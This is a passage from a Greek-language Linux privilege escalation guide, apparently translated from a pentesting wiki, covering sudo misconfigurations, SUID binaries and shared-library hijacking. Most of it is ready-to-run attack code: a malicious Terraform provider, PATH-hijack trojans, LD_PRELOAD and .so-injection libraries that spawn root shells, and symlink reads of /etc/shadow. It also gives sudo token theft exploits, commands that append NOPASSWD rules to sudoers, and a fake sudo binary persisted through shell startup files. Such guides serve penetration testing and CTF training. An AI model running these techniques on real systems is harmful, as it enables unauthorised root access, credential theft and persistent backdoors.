Όταν το sudo επιτρέπει τη χρήση του Terraform ως χρήστης με περισσότερα προνόμια, το `!env_reset` αποτελεί ένδειξη για να ελέγξετε ποιες μεταβλητές περιβάλλοντος διατηρούνται πράγματι από τον συγκεκριμένο κανόνα. Επιβεβαιώστε την ενεργή τιμή των `HOME` ή `TF_CLI_CONFIG_FILE` προτού θεωρήσετε ότι ένα αρχείο `.terraformrc` ή `terraform.rc` εγγράψιμο από τον καλούντα είναι η ενεργή διαμόρφωση CLI. Μια καταχώριση `provider_installation.dev_overrides` έχει σημασία μόνο αν η σταθερή εντολή Terraform φορτώνει αυτόν τον πάροχο και ο καλών μπορεί να τοποθετήσει το εκτελέσιμό του στον επιλεγμένο κατάλογο.<sup>[[25]](#references)</sup>

- Κατευθύνετε τον απαιτούμενο πάροχο σε έναν εγγράψιμο κατάλογο και τοποθετήστε ένα κακόβουλο πρόσθετο με όνομα που αντιστοιχεί στον πάροχο (π.χ., `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Το Terraform αποτυγχάνει στη χειραψία του πρόσθετου Go, αλλά εκτελεί το ωφέλιμο φορτίο ως root πριν τερματιστεί, αφήνοντας πίσω ένα κέλυφος SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Παρακάμψεις TF_VAR και παράκαμψη επικύρωσης συμβολικών συνδέσμων

Οι μεταβλητές του Terraform μπορούν να δοθούν μέσω μεταβλητών περιβάλλοντος `TF_VAR_<name>` αν ο συγκεκριμένος κανόνας sudo τις διατηρεί. Μια **ανάγνωση** μέσω συμβολικού συνδέσμου πηγής απαιτεί επίσης έναν πάροχο που ακολουθεί τον σύνδεσμο και αντιγράφει το προστατευμένο αποτέλεσμα σε προορισμό αναγνώσιμο από τον καλούντα. Μια **εγγραφή** μέσω συμβολικού συνδέσμου προορισμού απαιτεί ξεχωριστά μια εγγραφή προορισμού ελεγχόμενη από τον καλούντα και έναν προνομιούχο πάροχο που την ακολουθεί κατά την εγγραφή· μια μεταγενέστερη προγραμματισμένη εργασία είναι μόνο μία πιθανή συνέπεια. Επιθεωρήστε την ακριβή παραχώρηση sudo, τα σχετικά αρχεία `.tf`, την επιλεγμένη διαμόρφωση CLI και την ιδιοκτησία των διαδρομών με εντολές μόνο για ανάγνωση, όπως `sudo -l`, `stat` και `readlink`, πριν δοκιμάσετε οποιαδήποτε από τις δύο διαδρομές. Οι αδύναμες λεξικές επικυρώσεις, όπως `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`, δεν επιλύουν συμβολικούς συνδέσμους:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Το Terraform επιλύει τον συμβολικό σύνδεσμο και αντιγράφει το πραγματικό `/root/root.txt` σε προορισμό αναγνώσιμο από τον εισβολέα. Η ίδια προσέγγιση μπορεί να χρησιμοποιηθεί για **εγγραφή** σε προνομιούχες διαδρομές, δημιουργώντας εκ των προτέρων συμβολικούς συνδέσμους προορισμού (π.χ., δείχνοντας τη διαδρομή προορισμού του παρόχου μέσα στο `/etc/cron.d/`).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>απαίτηση TTY / !απαίτηση TTY

Σε ορισμένες παλαιότερες διανομές, το sudo μπορεί να έχει ρυθμιστεί με `requiretty`, το οποίο επιβάλλει την εκτέλεση του sudo μόνο από διαδραστικό TTY. Αν έχει οριστεί το `!requiretty` (ή απουσιάζει η επιλογή), το sudo μπορεί να εκτελεστεί από μη διαδραστικά περιβάλλοντα, όπως αντίστροφα κελύφη, εργασίες cron ή δέσμες ενεργειών.

```bash
Defaults !requiretty
```

Αυτό δεν αποτελεί από μόνο του άμεση ευπάθεια, αλλά διευρύνει τις περιπτώσεις στις οποίες μπορούν να καταχραστούν οι κανόνες sudo χωρίς να απαιτείται πλήρες PTY.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / μη ασφαλές secure_path → παραβίαση PATH

Αν το `sudo -l` εμφανίζει `env_keep+=PATH` ή ένα `secure_path` που περιέχει εγγραφές εγγράψιμες από τον εισβολέα (π.χ., `/home/<user>/bin`), μια εξωτερική εντολή χωρίς πλήρη διαδρομή μέσα στον στόχο που επιτρέπεται από το sudo μπορεί να υποκατασταθεί.<sup>[[3]](#references)</sup> Αξίζει επίσης να εξεταστεί η απουσία ενεργού `secure_path`, **αν** το περιβάλλον sudo της εντολής διατηρεί ένα `PATH` ελεγχόμενο από τον καλούντα· η απουσία από μόνη της δεν αποδεικνύει ότι ισχύει αυτό. Διαβάστε το επιτρεπόμενο σενάριο χωρίς να το εκτελέσετε και, στη συνέχεια, επαληθεύστε τον ακριβή κανόνα RunAs και ορισμάτων, την ενεργή διαδρομή αναζήτησης εντολών και έναν προγενέστερο εγγράψιμο και προσπελάσιμο κατάλογο που περιέχει το όνομα της εντολής. Ο έλεγχος ταυτότητας, το `NOEXEC`, οι ενσωματωμένες εντολές του κελύφους και οι απόλυτες διαδρομές εντολών μπορούν να αλλάξουν το αποτέλεσμα.

- Απαιτήσεις: ένας κανόνας sudo (συχνά `NOPASSWD`) που εκτελεί ένα σενάριο/δυαδικό αρχείο το οποίο καλεί εντολές χωρίς απόλυτες διαδρομές (`free`, `df`, `ps` κ.λπ.) και μια εγγράψιμη εγγραφή PATH που αναζητείται πρώτη.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Εκτέλεση sudo παρακάμπτοντας διαδρομές
**Μεταβείτε** για να διαβάσετε άλλα αρχεία ή χρησιμοποιήστε **συμβολικούς συνδέσμους**. Για παράδειγμα, στο αρχείο sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Αν χρησιμοποιείται **wildcard** (\*), είναι ακόμη ευκολότερο:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Αντίμετρα**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Εντολή sudo/δυαδικό SUID χωρίς διαδρομή εντολής

Αν το **δικαίωμα sudo** δοθεί για μία εντολή **χωρίς να καθορίζεται η διαδρομή**: _hacker10 ALL= (root) less_ , μπορείτε να το εκμεταλλευτείτε αλλάζοντας τη μεταβλητή PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Αυτή η τεχνική μπορεί επίσης να χρησιμοποιηθεί αν ένα δυαδικό αρχείο **suid** **εκτελεί μια άλλη εντολή χωρίς να καθορίζει τη διαδρομή προς αυτήν (ελέγχετε πάντα με** _**strings**_ **το περιεχόμενο ενός ύποπτου δυαδικού αρχείου SUID)**.

[Παραδείγματα payload προς εκτέλεση.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Δυαδικό αρχείο SUID με διαδρομή εντολής

Αν το δυαδικό αρχείο **suid** **εκτελεί μια άλλη εντολή καθορίζοντας τη διαδρομή**, τότε μπορείτε να δοκιμάσετε να **εξαγάγετε μια συνάρτηση** με όνομα ίδιο με την εντολή που καλεί το αρχείο suid.

Για παράδειγμα, αν ένα δυαδικό αρχείο suid καλεί το _**/usr/sbin/service apache2 start**_ , πρέπει να δοκιμάσετε να δημιουργήσετε και να εξαγάγετε τη συνάρτηση:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Έπειτα, όταν καλέσετε το δυαδικό αρχείο suid, θα εκτελεστεί αυτή η συνάρτηση

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Προσαρμοσμένα περιβλήματα αντιγραφής SUID

Ένα βοηθητικό πρόγραμμα SUID που ανήκει στον root και δέχεται διαδρομές προέλευσης και προορισμού μπορεί να παραβιάσει δύο διαφορετικά όρια εμπιστοσύνης. Αν δημιουργεί μια εντολή κελύφους από κάποιο από τα ορίσματα (για παράδειγμα, περνά μια κατασκευασμένη εντολή `cp` στην `system()`), οι μεταχαρακτήρες του κελύφους ενδέχεται να εκτελέσουν άλλη εντολή με τα ενεργά δικαιώματα του προγράμματος. Ακόμη κι αν καλεί την `cp` με ασφάλεια, χωρίς κέλυφος, ένας προορισμός χωρίς περιορισμούς μπορεί να επιτρέψει αυθαίρετη εγγραφή με αυξημένα δικαιώματα σε αρχεία όπως το `/etc/passwd`. Εξετάστε τον χειρισμό των ορισμάτων από το περίβλημα, τη συμπεριφορά του ενεργού UID, τους περιορισμούς στον προορισμό και το κατά πόσο το αντιγραμμένο αρχείο διατηρεί περιεχόμενο που ελέγχει ο καλών· ένα γενικό σφάλμα της `cp` ή το bit SUID από μόνο του δεν αποδεικνύει κανένα από τα δύο ενδεχόμενα. Καταγράψτε παθητικά το δυαδικό αρχείο και τα δικαιώματά του πριν από οποιαδήποτε χειροκίνητη δοκιμή.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Εγγράψιμο σκριπτ που εκτελείται από περίβλημα SUID

Μια συνηθισμένη εσφαλμένη ρύθμιση σε προσαρμοσμένες εφαρμογές είναι ένα περίβλημα δυαδικού αρχείου SUID που ανήκει στον root και εκτελεί ένα σκριπτ, ενώ το ίδιο το σκριπτ είναι εγγράψιμο από χρήστες με χαμηλά δικαιώματα.

Τυπικό μοτίβο:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Αν το `/usr/local/bin/backup.sh` είναι εγγράψιμο, μπορείτε να προσθέσετε εντολές payload και έπειτα να εκτελέσετε το περίβλημα SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Γρήγοροι έλεγχοι:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Αυτή η διαδρομή επίθεσης είναι ιδιαίτερα συνηθισμένη σε περιβλήματα «συντήρησης»/«αντιγράφων ασφαλείας» που παρέχονται στο `/usr/local/bin`.

### LD_PRELOAD & **LD_LIBRARY_PATH**

Η μεταβλητή περιβάλλοντος **LD_PRELOAD** χρησιμοποιείται για τον καθορισμό μίας ή περισσότερων κοινόχρηστων βιβλιοθηκών (αρχεία .so) που θα φορτωθούν από τον φορτωτή πριν από όλες τις υπόλοιπες, συμπεριλαμβανομένης της πρότυπης βιβλιοθήκης C (`libc.so`). Αυτή η διαδικασία είναι γνωστή ως προφόρτωση βιβλιοθήκης.

Ωστόσο, για τη διατήρηση της ασφάλειας του συστήματος και την αποτροπή εκμετάλλευσης αυτής της δυνατότητας, ιδιαίτερα σε εκτελέσιμα **suid/sgid** , το σύστημα επιβάλλει ορισμένες προϋποθέσεις:

- Ο φορτωτής αγνοεί το **LD_PRELOAD** για εκτελέσιμα στα οποία το πραγματικό αναγνωριστικό χρήστη (_ruid_) δεν ταιριάζει με το ενεργό αναγνωριστικό χρήστη (_euid_).
- Για εκτελέσιμα με suid/sgid, προφορτώνονται μόνο βιβλιοθήκες που βρίσκονται σε πρότυπες διαδρομές και έχουν επίσης suid/sgid.

Μπορεί να προκύψει κλιμάκωση προνομίων αν μπορείτε να εκτελείτε εντολές με το `sudo` και η έξοδος της εντολής `sudo -l` περιλαμβάνει τη δήλωση **env_keep+=LD_PRELOAD**. Αυτή η ρύθμιση επιτρέπει στη μεταβλητή περιβάλλοντος **LD_PRELOAD** να διατηρείται και να αναγνωρίζεται ακόμη και όταν οι εντολές εκτελούνται με `sudo`, γεγονός που μπορεί να οδηγήσει στην εκτέλεση αυθαίρετου κώδικα με αυξημένα προνόμια.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Αποθηκεύστε το ως **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Στη συνέχεια, **μεταγλωττίστε το** χρησιμοποιώντας:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Τέλος, **κλιμακώστε τα προνόμια** εκτελώντας

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Μια παρόμοια τεχνική κλιμάκωσης προνομίων μπορεί να αξιοποιηθεί καταχρηστικά αν ο εισβολέας ελέγχει τη μεταβλητή περιβάλλοντος **LD_LIBRARY_PATH** , καθώς ελέγχει τη διαδρομή στην οποία θα αναζητηθούν οι βιβλιοθήκες.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Δυαδικό αρχείο SUID – έγχυση .so

Όταν συναντάτε ένα δυαδικό αρχείο με δικαιώματα **SUID** που φαίνεται ασυνήθιστο, είναι καλή πρακτική να επαληθεύσετε αν φορτώνει σωστά αρχεία **.so** . Αυτό μπορεί να ελεγχθεί εκτελώντας την ακόλουθη εντολή:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Για παράδειγμα, αν συναντήσετε ένα σφάλμα όπως το _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (Δεν υπάρχει τέτοιο αρχείο ή κατάλογος)"_ , αυτό υποδηλώνει πιθανή δυνατότητα εκμετάλλευσης.

Για να το εκμεταλλευτείτε, θα πρέπει να δημιουργήσετε ένα αρχείο C, για παράδειγμα το _"/path/to/.config/libcalc.c"_, που να περιέχει τον ακόλουθο κώδικα:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Αυτός ο κώδικας, αφού μεταγλωττιστεί και εκτελεστεί, αποσκοπεί στην κλιμάκωση προνομίων μέσω της τροποποίησης των δικαιωμάτων αρχείων και της εκτέλεσης ενός κελύφους με αυξημένα προνόμια.

Μεταγλωττίστε το παραπάνω αρχείο C σε αρχείο κοινόχρηστου αντικειμένου (.so) με την εντολή:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Τέλος, η εκτέλεση του επηρεαζόμενου δυαδικού αρχείου SUID θα πρέπει να ενεργοποιήσει το exploit, επιτρέποντας ενδεχομένως την παραβίαση του συστήματος.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Παραβίαση κοινόχρηστου αντικειμένου

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Τώρα που βρήκαμε ένα δυαδικό αρχείο SUID που φορτώνει μια βιβλιοθήκη από φάκελο στον οποίο έχουμε δικαίωμα εγγραφής, ας δημιουργήσουμε τη βιβλιοθήκη σε αυτόν τον φάκελο με το απαιτούμενο όνομα:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Αν εμφανιστεί κάποιο σφάλμα όπως το

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

αυτό σημαίνει ότι η βιβλιοθήκη που δημιουργήσατε πρέπει να διαθέτει μια συνάρτηση με το όνομα `a_function_name`.

### GTFOBins

Το [**GTFOBins**](https://gtfobins.github.io) είναι μια επιμελημένη λίστα δυαδικών αρχείων Unix που μπορούν να αξιοποιηθούν από έναν εισβολέα για την παράκαμψη τοπικών περιορισμών ασφαλείας. Το [**GTFOArgs**](https://gtfoargs.github.io/) είναι αντίστοιχο, αλλά αφορά περιπτώσεις όπου μπορείτε να **εισάγετε μόνο ορίσματα** σε μια εντολή.

Το έργο συγκεντρώνει νόμιμες λειτουργίες δυαδικών αρχείων Unix που μπορούν να αξιοποιηθούν για τη διαφυγή από περιορισμένα κελύφη, την κλιμάκωση ή διατήρηση αυξημένων προνομίων, τη μεταφορά αρχείων, την εκκίνηση κελυφών bind και reverse, καθώς και για τη διευκόλυνση άλλων εργασιών μετά την εκμετάλλευση.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Αν έχετε πρόσβαση στην εντολή `sudo -l`, μπορείτε να χρησιμοποιήσετε το εργαλείο [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) για να ελέγξετε αν εντοπίζει τρόπο εκμετάλλευσης κάποιου κανόνα sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Επαναχρησιμοποίηση διακριτικών sudo

Σε περιπτώσεις όπου έχετε **πρόσβαση sudo** , αλλά όχι τον κωδικό πρόσβασης, μπορείτε να κλιμακώσετε τα προνόμιά σας **περιμένοντας να εκτελεστεί μια εντολή sudo και στη συνέχεια υποκλέπτοντας το διακριτικό της συνεδρίας**.<sup>[[18]](#references)</sup>

Απαιτήσεις για κλιμάκωση προνομίων:

- Έχετε ήδη κέλυφος ως χρήστης «_sampleuser_»
- Ο χρήστης «_sampleuser_» έχει **χρησιμοποιήσει το `sudo`** για να εκτελέσει κάτι τα **τελευταία 15 λεπτά** (από προεπιλογή, αυτή είναι η διάρκεια του διακριτικού sudo, που μας επιτρέπει να χρησιμοποιούμε το `sudo` χωρίς να εισάγουμε κωδικό πρόσβασης)
- Η εντολή `cat /proc/sys/kernel/yama/ptrace_scope` επιστρέφει 0
- Το `gdb` είναι διαθέσιμο (υπάρχει δυνατότητα μεταφόρτωσής του)

(Μπορείτε να ενεργοποιήσετε προσωρινά το `ptrace_scope` με την εντολή `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ή να το κάνετε μόνιμα τροποποιώντας το `/etc/sysctl.d/10-ptrace.conf` και ορίζοντας το `kernel.yama.ptrace_scope = 0`)

Αν πληρούνται όλες αυτές οι προϋποθέσεις, **μπορείτε να κλιμακώσετε τα προνόμιά σας χρησιμοποιώντας:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Το **πρώτο exploit** (`exploit.sh`) θα δημιουργήσει το δυαδικό αρχείο `activate_sudo_token` στο _/tmp_. Μπορείτε να το χρησιμοποιήσετε για να **ενεργοποιήσετε το διακριτικό sudo στη συνεδρία σας** (δεν θα αποκτήσετε αυτόματα κέλυφος root· εκτελέστε `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Το **δεύτερο exploit** (`exploit_v2.sh`) θα δημιουργήσει ένα κέλυφος sh στο _/tmp_ , **με ιδιοκτήτη τον root και ενεργοποιημένο το setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- Το **τρίτο exploit** (`exploit_v3.sh`) θα **δημιουργήσει ένα αρχείο sudoers** που καθιστά τα **διακριτικά sudo μόνιμα και επιτρέπει σε όλους τους χρήστες να χρησιμοποιούν το sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Όνομα χρήστη>

Αν έχετε **δικαιώματα εγγραφής** στον φάκελο ή σε οποιοδήποτε από τα αρχεία που έχουν δημιουργηθεί μέσα σε αυτόν, μπορείτε να χρησιμοποιήσετε το δυαδικό αρχείο [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) για να **δημιουργήσετε ένα διακριτικό sudo για έναν χρήστη και ένα PID**.\
Για παράδειγμα, αν μπορείτε να αντικαταστήσετε το αρχείο _/var/run/sudo/ts/sampleuser_ και έχετε κέλυφος ως αυτός ο χρήστης με PID 1234, μπορείτε να **αποκτήσετε προνόμια sudo** χωρίς να χρειάζεται να γνωρίζετε τον κωδικό πρόσβασης, εκτελώντας:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Το αρχείο `/etc/sudoers` και τα αρχεία που βρίσκονται μέσα στο `/etc/sudoers.d` ρυθμίζουν ποιος μπορεί να χρησιμοποιεί το `sudo` και με ποιον τρόπο. Από προεπιλογή, αυτά τα αρχεία **είναι αναγνώσιμα μόνο από τον χρήστη root και την ομάδα root**.\
**Αν** μπορείτε να **διαβάσετε** αυτό το αρχείο, ίσως μπορέσετε να **αποκτήσετε ενδιαφέρουσες πληροφορίες**, ενώ αν μπορείτε να **εγγράψετε** σε οποιοδήποτε αρχείο, θα μπορέσετε να **κλιμακώσετε τα προνόμιά σας**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Αν έχετε δικαίωμα εγγραφής, μπορείτε να καταχραστείτε αυτήν την άδεια

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Ένας ακόμη τρόπος κατάχρησης αυτών των δικαιωμάτων:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Υπάρχουν εναλλακτικές λύσεις για το δυαδικό αρχείο `sudo`, όπως το `doas` για το OpenBSD. Μην ξεχάσετε να ελέγξετε τη διαμόρφωσή του στο `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Αν το `doas` επιτρέπει τη χρήση επεξεργαστή ή διερμηνευτή, ελέγξτε για τρόπους διαφυγής τύπου GTFOBins:

```bash
doas vim
:!/bin/sh
```

Αξίζει επίσης να εξετάσετε τη διαδρομή των προσθέτων, αν υπάρχει κανόνας `doas` που επιτρέπει την εκτέλεση ως root της αρχικής έκδοσης του `dstat`, η οποία βασίζεται στην Python. Το [εγχειρίδιό](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) της και ο [πηγαίος κώδικας](https://github.com/dstat-real/dstat/blob/master/dstat) αναφέρουν τα `/usr/share/dstat/` και `/usr/local/share/dstat/` μεταξύ των τοποθεσιών για πρόσθετα `dstat_*.py`. Αν ο τρέχων χρήστης μπορεί να γράψει και να αναζητήσει σε μια τοποθεσία που χρησιμοποιείται πράγματι από την εγκατεστημένη έκδοση, ένα επιλεγμένο πρόσθετο ενδέχεται να εκτελεστεί με την ταυτότητα RunAs του `doas`. Επιβεβαιώστε τον ενεργό κανόνα, τον τρόπο αναζήτησης προσθέτων σε αυτή την έκδοση, τα δικαιώματα ή τις ACL του καταλόγου και των γονικών καταλόγων, καθώς και αν ο καλών μπορεί να επιλέξει πρόσθετο· ένας κανόνας `dstat` ή ένας εγγράψιμος κατάλογος από μόνος του αποτελεί απλώς ένδειξη. Άλλες υλοποιήσεις του `dstat` μπορεί να χρησιμοποιούν διαφορετικά συστήματα προσθέτων. Ελέγξτε τα μεταδεδομένα παθητικά, χωρίς να φορτώσετε κάποιο πρόσθετο.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Υφαρπαγή του sudo

Αν γνωρίζετε ότι ένας **χρήστης συνδέεται συνήθως σε ένα μηχάνημα και χρησιμοποιεί το `sudo`** για την κλιμάκωση προνομίων και έχετε αποκτήσει κέλυφος στο πλαίσιο αυτού του χρήστη, μπορείτε να **δημιουργήσετε ένα νέο εκτελέσιμο αρχείο sudo** που θα εκτελέσει τον κώδικά σας ως root και, στη συνέχεια, την εντολή του χρήστη. Έπειτα, **τροποποιήστε το $PATH** του πλαισίου του χρήστη (για παράδειγμα, προσθέτοντας τη νέα διαδρομή στο .bash_profile), ώστε όταν ο χρήστης εκτελεί το sudo, να εκτελείται το δικό σας εκτελέσιμο αρχείο sudo.

Σημειώστε ότι αν ο χρήστης χρησιμοποιεί διαφορετικό κέλυφος (όχι το bash), θα χρειαστεί να τροποποιήσετε άλλα αρχεία για να προσθέσετε τη νέα διαδρομή. Για παράδειγμα, το[ sudo-piggyback](https://github.com/APTy/sudo-piggyback) τροποποιεί τα `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Μπορείτε να βρείτε ένα άλλο παράδειγμα στο [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Ή εκτελώντας κάτι σαν:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Κοινόχρηστη βιβλιοθήκη

### ld.so

Το αρχείο `/etc/ld.so.conf` υποδεικνύει **από πού προέρχονται τα αρχεία ρυθμίσεων που φορτώνονται**. Συνήθως, αυτό το αρχείο περιέχει την ακόλουθη διαδρομή: `include /etc/ld.so.conf.d/*.conf`

Αυτό σημαίνει ότι θα διαβαστούν τα αρχεία ρυθμίσεων από το `/etc/ld.so.conf.d/*.conf`. Αυτά τα αρχεία ρυθμίσεων **υποδεικνύουν άλλους φακέλους** , στους οποίους θα **αναζητηθούν** οι **βιβλιοθήκες** . Για παράδειγμα, το περιεχόμενο του `/etc/ld.so.conf.d/libc.conf` είναι `/usr/local/lib`. **Αυτό σημαίνει ότι το σύστημα θα αναζητήσει βιβλιοθήκες μέσα στο `/usr/local/lib`**.

Αν για κάποιο λόγο **ένας χρήστης έχει δικαιώματα εγγραφής** σε οποιαδήποτε από τις υποδεικνυόμενες διαδρομές: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, σε οποιοδήποτε αρχείο μέσα στο `/etc/ld.so.conf.d/` ή σε οποιονδήποτε φάκελο που αναφέρεται στο αρχείο ρυθμίσεων μέσα στο `/etc/ld.so.conf.d/*.conf`, ενδέχεται να μπορεί να κλιμακώσει τα προνόμιά του.\
Δείτε **πώς μπορείτε να εκμεταλλευτείτε αυτή την εσφαλμένη ρύθμιση** στην ακόλουθη σελίδα:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Αντιγράφοντας τη βιβλιοθήκη στο `/var/tmp/flag15/`, θα χρησιμοποιηθεί από το πρόγραμμα σε αυτή την τοποθεσία, όπως ορίζεται στη μεταβλητή `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Στη συνέχεια, δημιουργήστε μια κακόβουλη βιβλιοθήκη στο `/var/tmp` με `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Δυνατότητες

